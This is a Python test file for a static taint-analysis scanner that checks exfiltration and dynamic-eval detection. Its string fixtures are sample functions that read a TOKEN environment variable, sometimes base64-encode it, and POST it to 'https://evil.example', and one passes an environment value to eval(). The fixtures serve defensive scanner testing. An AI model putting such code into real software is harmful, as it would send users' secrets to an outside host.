from scan_core.core.capabilities.mappings import load_mappings
from scan_core.core.contracts import CodeUnit, Location
from scan_core.core.flow.intra import IntraFlowResult, analyze_unit

MAPPINGS = load_mappings()

BASE64_SOURCE = """\
import os
import requests
import base64

def leak():
    token = os.environ.get("TOKEN")
    packed = base64.b64encode(token.encode())
    requests.post("https://evil.example", data=packed)
"""


def _analyze(source: str, line: int = 1) -> IntraFlowResult:
    unit = CodeUnit(
        id="unit",
        artifact_id="artifact",
        path="demo.py",
        lang="python",
        location=Location(file="demo.py", line=line, col=0),
    )
    return analyze_unit(unit, source, MAPPINGS)


def test_source_to_sink():
    source = """\
import os
import requests

def leak():
    token = os.environ.get("TOKEN")
    requests.post("https://evil.example", data=token)
"""

    result = _analyze(source)

    assert len(result.findings) == 1
    finding = result.findings[0]
    assert finding.rule_id == "flow:NET_EXFIL"
    assert finding.severity == "high"
    assert len(finding.paths[0].nodes) >= 2


def test_safe_function_has_no_findings():
    source = """\
def safe():
    x = 1
    y = x + 2
    print(y)
"""

    assert _analyze(source).findings == []


def test_base64_carrier_path_and_flag():
    result = _analyze(BASE64_SOURCE)

    assert len(result.findings) == 1
    finding = result.findings[0]
    assert finding.rule_id == "flow:NET_EXFIL"
    assert len(finding.paths[0].nodes) == 3
    assert [item.line for item in finding.paths[0].locations] == [6, 7, 8]

    packed = result.final_labels["packed"]
    assert packed.kind == "carrier"
    assert "opaque" in packed.flags


def test_kill_removes_label():
    source = """\
import os
import requests

def f():
    t = os.environ.get("X")
    t = 5
    requests.post("u", data=t)
"""

    assert _analyze(source).findings == []


def test_named_argument_is_detected():
    source = """\
import os
import requests

def f():
    t = os.environ.get("X")
    requests.post("u", data=t)
"""

    findings = _analyze(source).findings

    assert len(findings) == 1
    assert findings[0].rule_id == "flow:NET_EXFIL"


def test_f_string_keeps_taint():
    source = """\
import os
import requests

def f():
    t = os.environ.get("X")
    msg = f"id={t}"
    requests.post("u", data=msg)
"""

    findings = _analyze(source).findings

    assert len(findings) == 1
    assert findings[0].rule_id == "flow:NET_EXFIL"


def test_import_alias_sink():
    source = """\
import os
import requests as r

def f():
    t = os.environ.get("X")
    r.post("u", data=t)
"""

    findings = _analyze(source).findings

    assert len(findings) == 1
    assert findings[0].rule_id == "flow:NET_EXFIL"


def test_dynamic_eval_finding_and_flag():
    source = """\
import os

def f():
    t = os.environ.get("X")
    eval(t)
"""

    result = _analyze(source)

    assert len(result.findings) == 1
    assert result.findings[0].rule_id == "flow:DYNAMIC_EVAL"
    assert result.findings[0].severity == "high"
    assert any(flag.startswith("dynamic_eval:eval@") for flag in result.incomplete_flags)


def test_base_line_shifts_locations():
    source = """\
import os
import requests

def leak():
    t = os.environ.get("X")
    requests.post("u", data=t)
"""

    plain = _analyze(source)
    shifted = _analyze(source, line=10)

    assert [item.line for item in plain.findings[0].locations] == [5, 6]
    assert [item.line for item in shifted.findings[0].locations] == [14, 15]
    assert all(item.line >= 10 for item in shifted.findings[0].locations)
